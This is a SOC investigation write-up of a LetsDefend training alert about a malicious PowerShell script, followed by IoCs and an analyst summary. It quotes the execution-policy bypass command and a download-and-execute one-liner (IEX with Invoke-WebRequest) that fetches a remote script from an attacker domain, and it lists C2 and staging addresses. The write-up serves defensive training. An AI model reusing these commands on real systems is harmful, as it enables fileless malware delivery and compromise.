SOC Investigation Walkthrough: Suspicious PowerShell Script (SOC153)

**Alert:** SOC153 - Suspicious Powershell Script Executed
**Date/Time:** Mar 14, 2024, 05:23 PM
**Severity:** Medium
**Platform:** Let's Defend
**Target Host:** 172.16.17.206 (Tony)

## Introduction
This write-up details the investigation of a suspicious PowerShell execution alert. The objective is to trace the attack chain from initial payload delivery, through local defense evasion, to the establishment of external Command and Control (C2).

---

## Phase 1: Initial Triage & Delivery Correlation
The alert indicated that a file named `payload_1.ps1` triggered a detection. To understand how the file arrived on the host, I reviewed the proxy logs for the victim's IP (`172.16.17.206`) immediately preceding the alert time.

**Findings:**
* **Time:** Mar 14, 2024, 05:22 PM (One minute before the alert)
* **Log Source:** Proxy
* **Action:** The user `LetsDefend` utilized `chrome.exe` to download the payload from an AWS S3 bucket: `https://files-ld.s3.us-east-2.amazonaws.com/payload_1.ps1`.
* **Action Taken:** The download was marked "Allowed," placing the file into the user's `Downloads` directory.

---

## Phase 2: Execution
To confirm execution, analized the log at exactly 05:23 PM. 

**Execution Command Logged:**
`"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" "-Command" "if((Get-ExecutionPolicy ) -ne 'AllSigned') { Set-ExecutionPolicy -Scope Process Bypass }; & 'C:\Users\LetsDefend\Downloads\payload_1.ps1'"`


This log confirmed successful execution and revealed a deliberate defense evasion technique. Windows restricts unsigned scripts by default. The attacker circumvented this by using `-Scope Process Bypass`, temporarily overriding the local Execution Policy for that specific PowerShell session, allowing the malicious script to run unhindered. A VirusTotal check of the file hash confirmed the payload was malicious.

---

## Phase 3: Secondary Staging 
By reviewing the payload execution, I discovered that `payload_1.ps1` contained a secondary execution block:

`"C:\Windows\system32\cmd.exe" /c "powershell -command IEX(IWR -UseBasicParsing 'https://kionagranada.com/upload/sd2.ps1')"`


The script utilized `Invoke-WebRequest` (IWR) to fetch another payload and `Invoke-Expression` (IEX) to execute it directly in memory (fileless malware). By correlating this with DNS and Firewall logs at 05:23 PM, I identified the staging server:
* **Domain:** `kionagranada.com`
* **Resolved IP:** `161.22.46.148` (Port 443 / HTTPS - Status: SUCCESS)

---

## Phase 4: Command & Control (C2) Identification
Following the in-memory execution of the stager, the malware needed to "phone home" to the attacker. 

**Proxy Log Discovery (17:23:46):**
* **Destination:** `91.236.116.163` (Port 80)
* **Request:** `GET HTTP://91.236.116.163/INDEX.PHP?ID=90059C37-1320-41A4-B58D-2B75A9850D2F&SUBID=9G6CLLE6`
* **Result:** Status Code 200 (Success) / Response Size 865


While analyzing the firewall logs, several other IPs were present. However, `91.236.116.163` was definitively identified as the C2 server for two reasons:
1. **Chronology:** The connection happened at the exact same second the secondary stager executed. 
2. **URL Structure:** The request included `?ID=` and `&SUBID=` parameters. This is classic "beaconing" behavior, where the malware generates a unique hardware identifier and registers the infected bot with the attacker's dashboard to request commands. 

*Note on Log Visibility:* Interestingly, this specific C2 connection was absent from the Let's Defend Endpoint "Network Action" tab for that time window. This reinforces a critical SOC concept: endpoint agents can experience sync delays or be evaded by in-memory malware. Always trust perimeter network devices (Proxy/Firewall) to verify true outbound routing.

---

## Phase 5: Containment & Playbook Execution
* **Threat Indicator:** Unknown or unexpected outgoing internet traffic.
* **Malware Status:** Malicious & Not Quarantined (The payload executed successfully).
* **C2 Status:** Accessed (Confirmed via Proxy HTTP 200 response).


---

## Indicators of Compromise (IoCs)
* **Initial Payload Name:** `payload_1.ps1`
* **Payload Hash (SHA-256):** `db8be06ba6d2d3595dd0c86654a48cfc4c0c5408fdd3f4e1eaf342ac7a2479d0`
* **Payload Source URL:** `https://files-ld.s3.us-east-2.amazonaws.com/payload_1.ps1`
* **Staging Domain:** `kionagranada.com`
* **Staging IP:** `161.22.46.148`
* **C2 IP Address:** `91.236.116.163`
* **C2 Beacon Pattern:** `HTTP://91.236.116.163/INDEX.PHP?ID=90059C37-1320-41A4-B58D-2B75A9850D2F&SUBID=9G6CLLE6`

---

## Analyst Note / Executive Summary
**Alert:** SOC153 - True Positive

Investigation confirms a True Positive compromise of the host `172.16.17.206` (Tony). Telemetry indicates the user downloaded a malicious PowerShell script (`payload_1.ps1`) from an external AWS S3 bucket via Google Chrome. The script successfully executed by explicitly bypassing the local PowerShell Execution Policy. 

Upon execution, the script utilized `Invoke-WebRequest` to silently download a secondary, in-memory payload from `kionagranada.com` (`161.22.46.148`). Immediately following this staging phase, the compromised host successfully established an active Command & Control (C2) beacon with the IP `91.236.116.163` over HTTP, successfully registering a Bot ID and receiving a response.